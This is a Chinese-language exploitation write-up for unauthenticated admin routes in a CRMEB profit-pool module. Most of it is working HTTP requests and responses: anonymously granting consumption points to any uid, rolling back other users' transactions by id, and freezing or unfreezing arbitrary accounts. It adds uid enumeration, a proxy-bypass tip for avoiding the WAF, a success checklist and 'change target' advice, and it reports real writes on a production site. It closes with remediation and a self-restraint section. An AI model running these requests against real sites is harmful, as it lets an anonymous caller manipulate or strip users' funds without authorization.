# CRMEB /sys/profit_pool/user 写路由组零鉴权：发放 / 回滚 / 冻结

> 同模块相邻条目（互补，勿当重复删）：
> - `crmeb-sys-profit-pool-unauth-config-overview`（id 577）：整组路由缺鉴权的总览 + 读配置/经营统计 + release/trigger。
> - `crmeb-sys-profit-pool-unauth-pii-write`（id 594）：整组读写总览 + 只读 PII 导出 + config 同值幂等写。
> - `crmeb-sys-profit-pool-equity-users-unauth-bulk-pii-export`（id 593）：equity_users 导出点深度展开。
> - `crmeb-profit-pool-grant-consume-unauth-cv-write`（id 600）：`grant_consume` 给任意 uid **加** 消费值(cv)。
> **本条只补 `/sys/profit_pool/user/*` 里尚未展开的三件事：`release_single` 按 1:5 比例把 cv 换成消费积分发放、`op_undo` 按流水 id 回滚（可反夺他人发放）、`freeze/unfreeze` 冻结任意账户。** 594 出于安全纪律禁止真实写入，600 只覆盖 grant_cv 方向；本条给出 release_points 方向的端到端写入 + 回滚复原。

## 1. 业务含义

- `consume_value`（cv，消费值）与 `points`（消费积分）是资金池释放、返佣、积分兑换的计算基数，本质是用户资金权益。
- `release_single` → 内部 `op_type=release_points`：扣减用户 cv，按 `cv_convert_ratio`（该站实测 5，即 1 cv → 5 points）发放消费积分。
- `op_undo` → 按操作流水 id 撤销一次资金操作并回滚账本，会写 `undone=1` 与 `undo_admin_id`。
- `freeze/unfreeze` → 置 `account_frozen` 0/1，控制该账户能否继续参与释放。
- 三者同属 `/sys/profit_pool/user` 子路由组，**整组漏挂管理员鉴权中间件**。

## 2. 前置条件

1. 站点为 CRMEB 系（PHP），后台路由前缀 `/sys`（adminapi）。
2. 部署了二开「权益池/资金池」模块：特征路由 `/sys/profit_pool/*`，前端页面 `/equity_pool/admin/equity_pool_overview.html`、`equity_pool_users.html`，或在 JS 中搜 `/sys/profit_pool`。
3. 无需账号、Cookie、X-Token、Authorization。
4. 需要真实 uid：先走无鉴权 `GET /sys/profit_pool/equity_users?page=1&limit=1000` 枚举（实测单次返回 65 个 uid）。
5. **必须 `curl --noproxy '*'` 直连源站**：本地代理会改源 IP，可能被 WAF 拦成 403/空包，误判成接口不存在。

## 3. 鉴权判据（零副作用，先做这一步）

```
POST /sys/profit_pool/user/release_single HTTP/2
Host: <target>
Content-Type: application/json

{}
→ HTTP/2 200  {"status":400,"message":"请选择用户"}
```

```
{"uid":0}
→ {"status":400,"message":"请选择用户"}
```

返回的是**业务参数校验错误**而非 `{"status":400,"message":"请登录"}` / 401 / 302，说明请求已穿过鉴权中间件抵达控制器。

对照组（同站标准 /sys 接口正常鉴权）：

```
GET /sys/user/detail/1         → {"status":400,"message":"请登录"}
GET /sys/system/admin/lst      → {"status":400,"message":"请登录"}
```

⇒ `/sys` 前缀整体有会话中间件，唯独 `profit_pool` 整组（含 user 子组）漏挂。

## 4. 真实发放（release_single）

### 4.1 写前基线

```
GET /sys/profit_pool/equity_users?page=1&limit=1000
→ uid=10008, consume_value=18279.33（另记 points=3.36、op_lst 已有最大 id）
GET /score/api.php?action=gate&uid=10008&key=<SCORE_GATE_KEY>
→ {"code":0,"data":{"has_points":true,"total":18282.69,"uid":10008}}
```

### 4.2 请求

```
POST /sys/profit_pool/user/release_single HTTP/2
Host: <target>
Content-Type: application/json

{"uid":10008,"amount":0.01}
```

### 4.3 回显

```
HTTP/2 200
{"status":200,
 "message":"释放成功：扣减消费值 0.01，发放消费积分 0.05",
 "data":{"uid":10008,"deduct_cv":0.01,"release_points":0.05,
         "before_cv":18279.33,"after_cv":18279.32,
         "before_points":3.36,"after_points":3.41,
         "op_id":21}}
```

`amount` 是 **cv 金额**，实际发放积分为 `amount × cv_convert_ratio(5)`。uid 与金额完全由请求方指定，无任何身份约束。

### 4.4 对账一：操作流水

```
GET /sys/profit_pool/user/op_lst?uid=10008
→ {"status":200,"data":{"list":[
     {"id":21,"op_type":"release_points","amount_cv":"0.01","amount_points":"0.05",
      "before_cv":"18279.33","after_cv":"18279.32",
      "before_points":"3.36","after_points":"3.41","admin_id":0}
   ]}}
```

`admin_id=0` + 无 Cookie 仍落账 ⇒ 匿名操作被记录为系统操作。

### 4.5 对账二：聚合字段

```
GET /sys/profit_pool/equity_users?page=1&limit=1000
→ uid=10008 consume_value 18279.33 → 18279.32（增量 -0.01）
```

### 4.6 对账三：跨模块回读（最强证据）

```
GET /score/api.php?action=gate&uid=10008&key=<SCORE_GATE_KEY>
→ {"code":0,"data":{"has_points":true,"total":18282.73,"uid":10008}}   （写前 18282.69）
```

不同代码路径的两个模块给出同一增量（+0.01 cv / +0.05 points 汇总为 +0.04 total），排除单接口回显伪造。

> `<SCORE_GATE_KEY>` 是该模块前端硬编码的访问 key，从同站 JS/页面资源中取；它不是管理员凭据，但仍按凭据对待，不写入正文。

## 5. op_undo：按流水 id 回滚（双向风险）

```
POST /sys/profit_pool/user/op_undo HTTP/2
Host: <target>
Content-Type: application/json

{"id":21}
```

```
HTTP/2 200
{"status":200,"message":"已撤销并回滚",
 "data":{"uid":10008,"amount_cv":0.01,"amount_points":0.05,
         "before_cv":18279.32,"after_cv":18279.33,
         "before_points":3.41,"after_points":3.36}}
```

回读：`op_lst` 中 id=21 变为 `undone=1`、`undo_admin_id=0`；`/score` gate 回到 18282.69 —— 测试写入完整复原。

**危害是双向的**：既能复原自己的写入，也能拿到**他人**真实流水的 id（`op_lst` 本身无鉴权可枚举）后逐个 `op_undo`，把管理员已正常发放给用户的消费值/积分撤走 ⇒ 定向剥夺任意用户资产。

## 6. freeze / unfreeze：冻结任意账户

```
POST /sys/profit_pool/user/freeze HTTP/2
Content-Type: application/json

{"uid":99999999}
→ HTTP/2 200 {"status":200,"message":"已冻结该账户","data":{"account_frozen":1}}

POST /sys/profit_pool/user/unfreeze
{"uid":99999999}
→ HTTP/2 200 {"status":200,"message":"已解冻该账户","data":{"account_frozen":0}}
```

注意：**不存在的 uid 也返回成功**，说明该接口不校验用户存在性与调用者身份，直接按 uid 写状态位。可用于批量停发任意用户释放、或解冻被风控冻结的账户。

## 7. 判据速记

| 现象 | 结论 |
|---|---|
| 空 body / uid=0 → 「请选择用户」 | 已越过鉴权，漏洞存在 |
| release_single 返回 `{"status":200,"message":"释放成功..."}` 且带 before/after | 真实落账 |
| `release_points = amount × 5` | 命中默认 cv_convert_ratio=5 |
| op_lst 新增 `op_type=release_points`、`admin_id=0` | 流水侧闭环 |
| equity_users 的 consume_value 减 amount | 聚合字段闭环 |
| `/score/api.php?action=gate` total 同步变化 | 跨模块闭环 = 实锤 |
| op_undo 返回「已撤销并回滚」+ undone=1 | 回滚链可用（也意味着可反夺他人） |
| freeze 对不存在 uid 也 success | 无身份/无存在性校验 |
| 任一环节返回「请登录」 | 该路由已修 |
| 404 | 无此二开模块，换目标 |
| 三处增量不一致 | 有冻结/换算/四舍五入逻辑；注意 cv 与 points 是两个账，total 是汇总 |

## 8. 失败常见原因

- **没加 `--noproxy '*'`**：本地代理改源 IP 被 WAF 拦成 403 / 空包，误判接口不存在。
- **uid 猜错**：先 `equity_users` 枚举真实 uid；`grant_consume` 会返回「用户不存在」，而 `freeze/unfreeze` 对任意 uid 都返回成功（别把后者的 success 当成 uid 有效）。
- **amount 缺失或为 0**：返回业务校验错误，别当成「已修复」。
- **以为 amount 是积分数**：amount 是 cv，积分按 `cv_convert_ratio` 换算（默认 5）。
- **只打一个接口就收工**：必须 op_lst + equity_users + `/score/api.php` 至少再多两处回读。
- **忘记用 op_undo 复原**：生产写入会改客户资金，写完必须回滚并回读 undone=1。
- **走 `/sys/profit_pool/user/list` 之类臆想路由**：返回「接口不存在」是正常的，二开模块用 `equity_users`、`op_lst`（下划线）。

## 9. 影响与修复

- **影响**：匿名者同时具备「向任意用户账本发放积分」「按流水回滚/剥夺任意用户已发放积分」「冻结/解冻任意账户」三项后台能力。资金池释放与返佣以 cv/points 为基数，等于任意操纵用户资金权益，且可反向定向打压他人。
- **修复**：`/sys/profit_pool` 整组（含 user 子组）挂 CRMEB 管理员鉴权中间件；资金写接口加二次确认、操作审计、幂等令牌、金额上下限；`op_undo` 需校验流水归属与操作者权限；`freeze/unfreeze` 需校验用户存在性。

## 10. 操作纪律

- 生产环境真实写入会改客户资金。优先用空 body / uid=0 的空参探测完成定性（零副作用）。
- 若必须实证：只写 0.01，**立刻**用 `op_undo` 复原并回读 `undone=1` + 跨模块 gate 回到基线；禁止批量刷、禁止大额、禁止对他人真实流水做 undo。
- 冻结测试用完必须 `unfreeze` 复原；对不存在的 uid 做状态位测试优先于真实用户。
- 落盘前对 uid、昵称、手机号、商户名脱敏；`<SCORE_GATE_KEY>` 一律写成占位符。